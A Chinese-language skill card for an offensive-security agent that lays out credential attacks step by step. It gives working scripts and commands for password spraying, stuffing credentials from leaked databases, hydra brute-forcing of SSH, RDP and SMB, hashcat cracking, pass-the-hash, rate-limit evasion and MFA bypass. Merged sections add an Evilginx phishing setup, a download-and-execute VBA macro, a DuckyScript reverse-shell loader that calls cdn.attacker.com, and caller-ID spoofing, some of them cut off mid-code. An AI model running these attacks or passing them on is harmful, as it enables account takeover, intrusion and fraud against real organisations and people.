---
name: credential-attack
aliases: ["登录口拿字典试", "验证码怎么自动过", "hashcat模式选哪个", "哈希脱不出来换PtH"]
description: >-
  拿到账号面之后的凭据试打工序。触发：已有登录口/账号表/哈希、要试默认口令、
  要喷洒、要撞库、要把 hashcat 模式选对、或哈希脱不出来想换 PtH。
  产出：可登录的凭据（每条带登录回显）+ 离线破解结论 + 走 PtH 的替代路径。
  补充触发词：验证码、captcha、自动过、识别、重放、一次性验证码复用。
tags: [credential-attack, 凭据, 验证码, captcha]
group: auth
chain_stage: ② 认证面·凭据试打
absorbed:
  - auth-brute
  - admin-credential-hunt（默认口令与短字典段）
  - 默认口令表
  - hashcat 模式表
  - auth-agent
  - hunt-brute-force
  - hunt-mfa-bypass
version: 1.0.0
---

# 凭据攻击（在线试打与离线破解）

## 一、触发信号

- 手上有登录口（`/admin/login`、`/api/auth/token`、`ssh:22`、`rdp:3389`、`mssql:1433`），账号面已测绘，缺口令。
- 有账号表不知道密码，或有口令不知道账号。
- 有哈希（`$6$`、`$2y$`、NTLM、NetNTLMv2、`$krb5tgs$`），要判「脱得出来还是直接 PtH」。
- 有人催「跑个大字典」——这句本身就是信号：先按下面的顺序把更高 ROI 的刀走完。

## 二、判据四档

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | 用该凭据**实际登录成功一次**（后台进到管理壳、`ssh` 出 shell、`mysql -e 'select 1'` 回行），且与「必然失败凭据」的基线响应有差异 | 目标 + 账号 + 明文 + 登录回显原文 |
| `unverified` | 拿到明文/哈希未登录验证，或只拿到 302 没跟到落地页 | 只进台账，不进报告 |
| `hint` | 只有用户名规律、只有哈希格式、只有配置里的 `${DB_PASS}` 引用 | 来源文件 + 行号 |
| `false-positive` | 响应是 catch-all（不存在路径也回同一页）、WAF 页、CDN 502、占位符口令（`changeme`/`xxxx`/`${VAR}`） | 排除原因 + 基线请求 |

硬门槛：① 成功**不是看 200**，同模板 SPA 对所有未知路径回同一 `index.html`，一律与「必然失败」基线做差；② `locked=true`/`429`/`账户锁定10分钟` 出现即停，不 sleep、不换 IP 重撞同一账号；③ 在线爆破排最后：默认口令 → 泄露面取密码 → 认证绕过 → 未授权接口 → 自助注册 → 短字典（到此为止）。

## 三、命令

### 3.1 短字典纪律（先立规矩）

```bash
printf '%s\n' 'admin:admin' 'admin:admin123' 'admin:Admin@123' 'admin:123456' \
  'root:root' 'root:toor' 'test:test123' 'administrator:Admin@123' > /tmp/short.txt
wc -l /tmp/short.txt      # ≤30 行，硬上限；一轮打完立刻切面
```

默认口令查产品本身，不靠猜：Nacos `nacos/nacos`、Grafana `admin/admin`、Tomcat manager `tomcat/tomcat`、Jenkins 初始码在 `/var/jenkins_home/secrets/initialAdminPassword`、Druid 与 `actuator` 常无鉴权。产品有专卡的走专卡。

### 3.2 喷洒：一账号一发（比一号多口令安全一个量级）

```bash
python3 - <<'PY'
import requests, time
URL="https://<TARGET>/api/admin/login"; H={"Content-Type":"application/json"}
USERS=[l.strip() for l in open("/tmp/users.txt") if l.strip()]
base=requests.post(URL,json={"username":"zq7x9k2m4p","password":"Zz9!aa11"},headers=H,timeout=15).text
for pw in ["Admin@123","admin123","Aa123456","P@ssw0rd","12345678"]:      # 每轮只换一个口令维度
    for u in USERS:
        r=requests.post(URL,json={"username":u,"password":pw},headers=H,timeout=15)
        if r.text!=base: print("CAND",u,pw,r.status_code,r.text[:150])
        if any(k in r.text for k in ("锁定","频繁","429","try again")): print("LOCK-STOP"); raise SystemExit
        time.sleep(0.25)
PY
```

纪律：**同一账号在一次喷洒里只消耗 1 次尝试**，整轮不锁死任何号；每轮换一个口令维度（默认 → 品牌衍生 → 年份），而不是换更大的字典。锁定阈值与记账键先在 `auth-oracle-enum` 量完。

### 3.3 撞库：泄露库定向，不是大字典

```bash
grep -iE '@<TARGET_DOMAIN>' /path/to/leak.txt | awk -F: '{print $1":"$2}' | sort -u > /tmp/cand.txt
wc -l /tmp/cand.txt; head -3 /tmp/cand.txt      # 先验格式与条数，再按 3.2 的 harness 一账号一发投
```

泄露库里的老口令往往就是当前口令，一发就中；打第二发才是浪费窗口。

### 3.4 HTTP 表单与 OAuth2 password grant

```bash
curl -sk "https://<TARGET>/admin/login" | grep -oE 'name="[a-zA-Z_]+"' | sort -u   # 契约别猜
hydra -L /tmp/users.txt -P /tmp/short.txt <TARGET> https-post-form \
  "/admin/login:username=^USER^&password=^PASS^:F=用户名或密码错误" -t 4 -f -V
# OAuth2 password grant 必须 form-urlencoded；发 JSON 会永远回「用户名或密码错误」
curl -sk -X POST "https://<TARGET>/api/auth/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'grant_type=password&username=<USER>&password=<PASS>'
```

新注册账号密码确定正确却登不进时，**先怀疑 content-type，不要怀疑密码**（这是全假阴性的第一大原因）。

### 3.5 服务端口在线试打

```bash
for S in ssh ftp mssql mysql; do hydra -L /tmp/users.txt -P /tmp/short.txt $S://<TARGET_IP> -t 3 -f; done
hydra -L /tmp/users.txt -P /tmp/short.txt rdp://<TARGET_IP> -t 2 -f
netexec smb <TARGET_IP> -u /tmp/users.txt -p /tmp/short.txt --continue-on-success
```

RDP/SMB 默认按账号锁（常见 5 次/30 分钟），`-t` 压到 2 且只用 ≤10 行口令。

### 3.6 离线破解：先把模式选对

| 哈希形态 | `-m` | 哈希形态 | `-m` |
|---|---|---|---|
| `$2a/$2b/$2y` bcrypt | `3200` | `$6$` sha512crypt | `1800` |
| `$1$` md5crypt | `500` | `$5$` sha256crypt | `7400` |
| `$P$/$H$` phpass | `400` | 32 位 hex（NTLM） | `1000` |
| LM | `3000` | NetNTLMv1 / v2 | `5500` / `5600` |
| `$krb5tgs$23$` | `13100` | `$krb5asrep$23$` | `18200` |
| `$DCC2$` | `2100` | JWT HS256 | `16500` |
| MySQL 4.1+ `*HEX` | `300` | WPA EAPOL/PMKID | `22000` |

```bash
hashid '<HASH>'; haiti '<HASH>'                                   # 先识别
hashcat -m 1000 -a 0 /tmp/ntlm.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule -O
john --wordlist=/usr/share/wordlists/rockyou.txt --format=sha512crypt /tmp/shadow.txt
hashcat -m 3200 -a 0 /tmp/bcrypt.txt /tmp/target_words.txt -O     # bcrypt 只投定向字典
```

**先做已知明文自检**：拿自己造的、已知口令的哈希跑一遍，模式对了才继续，否则整晚算力打在错的模式上。

### 3.7 脱不出来就改走 PtH（不算失败，算换路）

```bash
netexec smb <CIDR> -u <USER> -H <NTLM> --continue-on-success
impacket-psexec <DOMAIN>/<USER>@<TARGET_IP> -hashes :<NTLM>
impacket-wmiexec <DOMAIN>/<USER>@<TARGET_IP> -hashes :<NTLM>
evil-winrm -i <TARGET_IP> -u <USER> -H <NTLM>
export KRB5CCNAME=/tmp/<USER>.ccache && impacket-smbclient -k -no-pass <TARGET>.<DOMAIN>
```

判据：`STATUS_LOGON_FAILURE` = 凭据不对；`STATUS_ACCESS_DENIED` = 凭据对、权限不够（记 `confirmed` 的凭据，权限另算）。

### 补充：auth-agent 的可执行细节

**预算与早停（把「试多少发」变成硬数字，别靠感觉）**

| 项 | 上限 | 说明 |
|---|---|---|
| 单入口总尝试 | ≤120 次 | 未明确授权更多时按这个封顶 |
| 产品默认凭据 | ≤10 次 | 有验证码时也先打这 10 组高价值组合 |
| 动态衍生口令 | 高置信关键词 ≤15 条 / 低置信 ≤5 条 | 禁止对关键词做笛卡尔积 |
| Top-100 弱口令 | 用剩余预算截断 | 不要求全遍历 |

- **早停判断（进第二阶段前先做）**：若既无登录口、也无注册/找回/验证码/刷新令牌/注销/OAuth-OIDC-SAML 流程，记「未发现可验证认证攻击面」后停，不去盲试普通业务接口。
- 用户名候选顺序：产品默认用户名 → 页面/JS/API 响应暴露的测试账号 → 通用表 `admin/administrator/root/test/user/guest`；先跑 5 发以内探限流/锁定/验证码/枚举的**触发条件与绑定键**，再决定要不要继续。
- 口令优先级固定：产品默认凭据 → 动态衍生（域名/公司名/后台标题/版本衍生）→ Top-100 → 停。
- 成功判定禁止只看状态码：要「登录后 Cookie/Token + 跳转到已认证页 + 受保护资源可读」三者之一；只缺限流/锁定/验证码而没登进去，记「认证保护机制缺陷」，不得写成账户接管。
- 只发现缺限流 ≠ 弱口令；验证码字段存在 ≠ 真校验（传空 `captcha` 仍进凭据判定）。
- **2026 新增认证面（传统字典打不到，另有专卡）**：Passkey/WebAuthn——HiPass CTAP 劫持、Chrome CVE-2026-13029 UAF、enrollment 阶段 XSS 改绑凭据；撞密码之前先看注册/绑定流程是不是比密码弱。

### 补充：auth-brute 的可执行细节

**产品指纹对应登录端点（同一个 admin:admin，路径/content-type 全不同，猜错就是全假阴性）**

```bash
# ThinkPHP / FastAdmin：JSON 接口 + XHR 头
curl -sk "https://<TARGET>/admin/login" -X POST -H 'Content-Type: application/json' \
  -H 'X-Requested-With: XMLHttpRequest' -d '{"username":"admin","password":"admin123"}' | python3 -m json.tool
# WordPress：先拿 testcookie，再看 Dashboard
curl -sk "https://<TARGET>/wp-login.php" -c /tmp/wp.txt -X POST \
  -d 'log=admin&pwd=admin123&wp-submit=Log+In&redirect_to=%2Fwp-admin%2F&testcookie=1' \
  -H 'Cookie: wordpress_test_cookie=WP+Cookie+check' -L | grep -iE 'Dashboard|incorrect|错误'
wpscan --url "https://<TARGET>" --usernames admin,administrator --passwords /tmp/short.txt --max-threads 3 --request-timeout 15
# 芋道 yudao：admin-api 前缀；另试 Bearer test1（历史默认票）
curl -sk "https://<TARGET>/admin-api/system/auth/login" -X POST -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"admin123","captchaVerification":""}'
curl -sk "https://<TARGET>/admin-api/system/user/page" -H 'Authorization: Bearer test1'
# GVA gin-vue-admin：/api/base/login，默认 admin:Admin@123456 / Admin@123 / 123456
curl -sk "https://<TARGET>/api/base/login" -X POST -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"Admin@123456","captcha":"","captchaId":""}'
# Laravel / epay 模板：必须先取 csrf-token，否则永远验证失败
CSRF=$(curl -sk "https://<TARGET>/admin/" | grep -o 'csrf-token" content="[^"]*"' | cut -d'"' -f3)
curl -sk "https://<TARGET>/admin/auth/login" -X POST -H 'Content-Type: application/json' \
  -H "X-CSRF-TOKEN: $CSRF" -H "Referer: https://<TARGET>/admin/" -d '{"username":"admin","password":"admin123","enc":0}'
# hydra 打 JSON 接口（注意 -t 1 -w 5，避免锁号）
hydra -l admin -P /tmp/short.txt <TARGET_IP> https-post-form \
  '/api/login:{"username":"^USER^","password":"^PASS^"}:F=error' -t 1 -w 5 -f
```

**锁号特征串（命中即停，不要 sleep 等解锁）**：ThinkPHP `你还可以尝试N次`/`已被锁定`/`暂时禁止`；FastAdmin `账号或密码错误，请重试` + 计数；WordPress `ERROR: Too many failed login attempts`；GVA `{"code":7,"msg":"验证码错误"}`（验证码挂在密码之前 ⇒ 密码还没被校验）。

**撞库密码构造（账号即手机号时命中率最高的一档）**：手机号后 6 位 > 后 4 位×2 > 账号后 8 位 > 通用弱口令（`123456`/`888888`/`123123`/`666666`/`a123456`/`123456a`/`Aa123456`）；每账号 8–15 组即可，实测命中密码绝大多数就是 `123456`。

**长跑必备（几千个账号的撞库）**：`brute_progress.json` 记 `{done:["acc|pwd"], hits:[]}`，启动先 `loadProgress` 过滤已测；命中实时落 `hits.json`；外层 python wrapper 检测 done 标记，node 崩了 5 s 后重起。

**易踩坑**：① 失败过多时服务端回 `9999/系统繁忙`——跳过该账号剩余组合，别硬刚；② 登录后先查自己自证 IDOR 基线，再判别人（`101/105` 之类返回才是归属校验存在）；③ 排行榜 type=1 上榜 ≠ 真代理，`isAgent` 要登录确认；④ 错误码能区分账号存在（`rc=11` 密码错 vs `rc=1` 账号不存在）= 用户枚举已成立；⑤ 批量扫接口时别碰 `LOGON_EXIT`（scmd=11），一测就退会话，后续全 alloc failed。

### 补充：hunt-brute-force 的可执行细节

**限流必须分四态，只查 429 会漏判**

| 态 | 表现 | 可绕过 |
|---|---|---|
| 硬锁定 | N 次失败后账号禁用，**正确口令也失败** | 否（锁定本身可写 DoS） |
| 软 IP 限速 | `429` / 延迟随源 IP 上升 | 是，换头/换出口 |
| 验证码注入 | `200` 但 body 变成验证码页 | 看校验端点是否真在服务端 |
| **静默影子限速** | 一律 `200/401`，但请求被**丢弃** | 这就是陷阱：正确值也不再通过 |

```bash
# 影子限速 seed 测试：把真实 OTP 放在第 500 个位置；到 500 就不通过了 = 有限速（不是"无限流"）
KNOWN_GOOD="<当前真实OTP>"
for n in $(seq 0 600); do
  CODE=$([ "$n" = "500" ] && echo "$KNOWN_GOOD" || printf "%06d" "$n")
  curl -s -o /tmp/b -w "$n %{http_code} %{time_total} %{size_download}\n" -X POST "https://<TARGET>/api/verify-otp" \
    -H 'Content-Type: application/json' -H "Cookie: $SESSION" -d "{\"otp\":\"$CODE\"}"
done   # 三列一起看：status / time_total 上升 / body 体积变化 且 status 不变 = 影子限速
```

- **可达性才是影响，101 发只是必要条件**：`10^6 / 实测 req/s`（50 req/s ≈ 5.5 h 最坏、2.8 h 期望）；若码每 T 秒轮换，真实上界是 `req/s × T`，只有接近 10^6 才可爆。报告写这段数学，别真打满第三方。
- **枚举三通道一起测**：字符串/状态码 diff + **中位数时间差**（各 30 次取 median，valid 常 ~180 ms vs invalid ~40 ms）+ 找回密码/注册接口文案（`sent/exist/taken/not found`）。单次请求的差异是噪声。
- **IP 轮换绕过**：逐请求换 `X-Forwarded-For` / `X-Real-IP` / `X-Originating-IP` / `X-Client-IP` / `X-Remote-IP` / `X-Forwarded` / `Forwarded-For` / `CF-Connecting-IP` / `True-Client-IP`（也试逗号串与真 IP 前置/后置）；**证明方式是关掉轮换后 429 重现**，差值才是证据。
- **token 熵要量不要看**：`ent tokens.txt` 或 python 算 bits/char；hex/base64 先 `xxd -r -p` 看有无时间戳/计数器；`sort -n | awk 'NR>1{print $1-prev}'` 常量差 = 计数器型；<64 有效位（Burp Sequencer）即算发现。
- **ReDoS 与限流无关但常同批测**：`a…a!` 递增 5/10/15/20/25/30 字符看 `time_total`，**每 +5 字符延迟翻倍**才算，且要用同长度良性串做对照排除「就是慢」。
- ffuf 纪律：`-mc all -ac`（只用 `-mc 200` 会把 429/验证码整批过滤掉，看不到限速）+ `-rate 50`/`-p 0.1` 抖动；`seq -f "%06g" 0 100` 是 101 个值（含 0 与 100），不是 100。

### 补充：hunt-mfa-bypass 的可执行细节

密码对了卡在第二因子时，**不要再加大字典**，按这 11 条顺序打：

1. **敏感端点不强制 MFA**：改密码/改邮箱/换绑手机接口直接调，不带 OTP 也回 200 = 缺少 step-up。
2. **跳步（最常见）**：拿到 password 步之后的 pre-MFA cookie，直接访问 `/dashboard`——中间件常只护 `/mfa` 没护业务路由。
   ```bash
   curl -s -b "session=PRE_MFA_SESSION" "https://<TARGET>/dashboard"
   ```
3. **OTP 复用**：登录→用 `123456` 成功→登出→再登→同一码再试；通过 = 永不作废。
4. **响应篡改**：错码时把 `{"success":false}` 改成 `true`（或 401→200），服务端若随后续走 = 纯前端校验。
5. **无频率限制**：`seq -w 000000 999999` 全空间可达（`-t 5` 慢打，`-fc 400,429`）。
6. **校验竞态**：同一 OTP 并发 ≥30 发（HTTP/2 单包，Turbo Intruder `concurrentConnections=1`）命中 TOCTOU；**2–5 发几乎总是顺序解决，会假阴性**；判定 = >1 个 success（或 1 success + N 个 already-used），且事后重放该码应失败。
7. **备用码枚举**：纯数字 8 位 = 1 亿（5K req/s 数小时）；`XXXX-XXXX` 连字符会缩空间；看是 per-IP 还是 per-code 限速，用完是否作废（不作废 = 一码通吃所有账号）。
8. **设备信任升级**：设备 A 完成 MFA 拿到 remember-device cookie，换 IP/UA 复用，不再要求 MFA = 信任未绑定设备。
9. **设备码流程（RFC 8628）天然无 MFA 挑战**：`curl -s https://<TARGET>/.well-known/oauth-authorization-server | jq .device_authorization_endpoint`，存在则 `devicecode` → 骗受害者输 user_code → 轮询 `token` 端点拿 access+refresh。
10. **SSO 层绕过**：IdP 只验密码就签断言，SP 不检查 `AuthnContextClassRef` / OIDC `amr` 是否含 `mfa` ⇒ 直接放行。
11. **生物特征重放**：抓 `biometric_verified:true` 响应或签名断言，5 分钟后换会话重放，仍通过 = 无 nonce/时间戳/设备绑定。

```bash
# 每个状态迁移后审 JWT：缺 mfa claim / amr 无 mfa / auth_time 过旧 都是发现
for t in $(cat tokens.txt); do echo "$t" | cut -d. -f2 | base64 -d 2>/dev/null | jq '.amr,.acr,.mfa,.auth_time'; done
```

- 认证流程要按状态迁移拆开看：`POST /api/login`（发 pre-MFA cookie）→ `GET /mfa/challenge` → `POST /api/mfa/verify`（发正式票）→ `GET /dashboard` → `POST /api/change-password`；逐段问「能不能跳过中间那步」「同一 payload 能不能用两次」「并发下是否幂等」。
- 判据：单点绕过（仍需密码）= High；配合密码 oracle 或 cookie 窃取 = Critical；`/api/me` 回吐明文 `backup_codes` 这类是信息泄露升链，按 ATO 记。**新增 MFA 设备时不要求重新认证，本身就是一条发现**，不要写成"MFA 正常"。

### 补充：offensive-phishing 的可执行细节

> 源卡 `hermes-skills/security/offensive-phishing/SKILL.md`（19361 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Credential Harvesting with MFA Bypass**

```bash
# Install EvilGinx2
git clone https://github.com/kgretzky/evilginx2.git
cd evilginx2
make

# Configure and run
./evilginx2 -p phishlets/

# Inside the EvilGinx2 console:
config domain targetcorp-portal.com
config ipv4 203.0.113.50

# Load the Microsoft 365 phishlet
phishlets hostname o365 login.targetcorp-portal.com
phishlets enable o365
```

**Spear Phishing and Pretext Development**

```bash
# Gather target intelligence
# LinkedIn scraping for org chart and role identification
theHarvester -d targetcorp.com -b linkedin

# Email format enumeration
python3 -c "
# Common email formats to test
import itertools
first = 'john'
last = 'smith'
domain = 'targetcorp.com'
formats = [
    f'{first}.{last}@{domain}',
```

**Payload Delivery Vectors**

```vba
' Basic macro payload -- download and execute
' Place in ThisDocument or Auto_Open module
Sub AutoOpen()
    Dim url As String
    Dim path As String
    url = "https://cdn.targetcorp-portal.com/update.exe"
    path = Environ("TEMP") & "\svchost.exe"

    Dim xhr As Object
    Set xhr = CreateObject("MSXML2.XMLHTTP")
    xhr.Open "GET", url, False
    xhr.send

    Dim stream As Object
```

### 补充：offensive-social-engineering 的可执行细节

> 源卡 `hermes-skills/security/offensive-social-engineering/SKILL.md`（22933 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**USB Drop Attacks**

```text
# DuckyScript payload -- reverse shell via PowerShell
# Saved as inject.bin on the Rubber Ducky microSD

DELAY 1000
GUI r
DELAY 500
STRING powershell -w hidden -ep bypass -c "IEX((New-Object Net.WebClient).DownloadString('https://cdn.attacker.com/shell.ps1'))"
ENTER
DELAY 100
```

**OSINT for Targeting**

```bash
# LinkedIn scraping for employee enumeration
# Use linkedin2username for email format derivation
python3 linkedin2username.py -u user@email.com -c "TargetCorp" -s 1000

# theHarvester for multi-source OSINT
theHarvester -d targetcorp.com -b all -l 500

# Recon-ng for structured intelligence gathering
recon-ng
[recon-ng] > marketplace install all
[recon-ng] > modules load recon/companies-contacts/bing_linkedin_cache
[recon-ng] > options set SOURCE "TargetCorp"
[recon-ng] > run

# CrossLinked for LinkedIn enumeration without API
```

**Vishing (Voice Phishing)**

```bash
# Option 1: Twilio for caller ID manipulation
# Register a Twilio account and purchase a local number

pip install twilio

python3 <<'PYEOF'
from twilio.rest import Client

account_sid = "ACXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"
auth_token = "your_auth_token"
client = Client(account_sid, auth_token)

# Place a call with spoofed caller ID
call = client.calls.create(
    to="+1XXXXXXXXXX",        # Target number
    from_="+1XXXXXXXXXX",     # Your Twilio number (displayed)
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| 后台管理员可登录 | 建自己的入口 + 导出数据 | `account-takeover-chain` / `api-data-exfil` |
| 一组同口令跨多台主机 | 批量验证并标管理员登录面 | `lateral-movement` |
| 数据库凭据 | 只读验证 → 导 schema → 评估全量 | `db-privesc` → `api-data-exfil` |
| 域账号且未锁定 | 先测阈值再喷洒，然后看委派 | `ad-attack` |
| 只拿到哈希脱不出来 | PtH / PttT，不靠明文 | `lateral-movement` |
| 密码对了但卡 6 位 OTP | 别再撞密码 | `mfa-bypass` |
| 登录后是 JWT | 判签发/撤权/旧票 | `jwt-abuse` / `session-token-lifecycle` |

## 五、常见假阴性

1. **Content-Type 错**：OAuth2 password grant / FastAPI `/auth/token` 发 JSON 永远回「用户名或密码错误」。
2. **字段名靠猜**：RuoYi 系验证码字段叫 `validateCode` 不是 `captcha`；用错字段名的每一发都在消耗按账号记账的配额。
3. **验证码字段存在 ≠ 真校验**：传空 `captcha` 仍进凭据判定，别把「要过码」写进计划把可行性判死。
4. **锁定期间正确口令也失败**：锁校验在验密之前，别读成「口令不对」。
5. **限速期的 502 被当口令错**：整批假阴性、真命中被埋，502/空响应要重新入队。
6. **同账号跨入口共用锁**：域名与源站 IP 直连是同一个计数器，直连只绕 CDN、不绕锁。
7. **哈希脱不出来就写「拿不到」**：NTLM/票据根本不需要脱，先试 PtH 再谈破解。

## 六、清理与留痕

- 凭据落库写「目标 + 账号 + 明文/哈希 + 验证命令 + 回显」；报告只收 `confirmed`，`unverified` 留台账。
- `/tmp/short.txt`、`/tmp/users.txt`、泄露库切片用完 `shred -u`；落盘统一在 `runs/`，不进仓库。
- 每轮喷洒落 `runs/spray-<target>-<ts>.jsonl`（`user/pw/status/text/t`），便于复盘从第几发开始锁。
- 撞库只用授权内的泄露数据，且只打账号面，不因库里带口令就去撞第三方服务；出口走 `<VPS>` 上的受控代理、收信落点用 `<COLLAB>`，跑完都关掉。
- 收尾把被锁账号与到期时间写进交付说明，避免交接后重复踩锁。

## 七、与相邻卡分工

- `auth-oracle-enum`：**前置**。账号表、锁定阈值、记账键、字段名都在那边产出，本卡不做枚举。
- `admin-credential-hunt`：找密码去哪找（`.env`/heapdump/日志/`actuator`）在那边，本卡只管「拿到之后怎么试」。
- `mfa-bypass`：密码对了但过不了第二因子，转那边，不要加大字典。
- `lateral-movement`：PtH/票据的横向面在那边，本卡只给到「怎么绕开破解」。
- `opsec-hygiene`：噪声预算、锁定代价、出口分离的账在那边核。
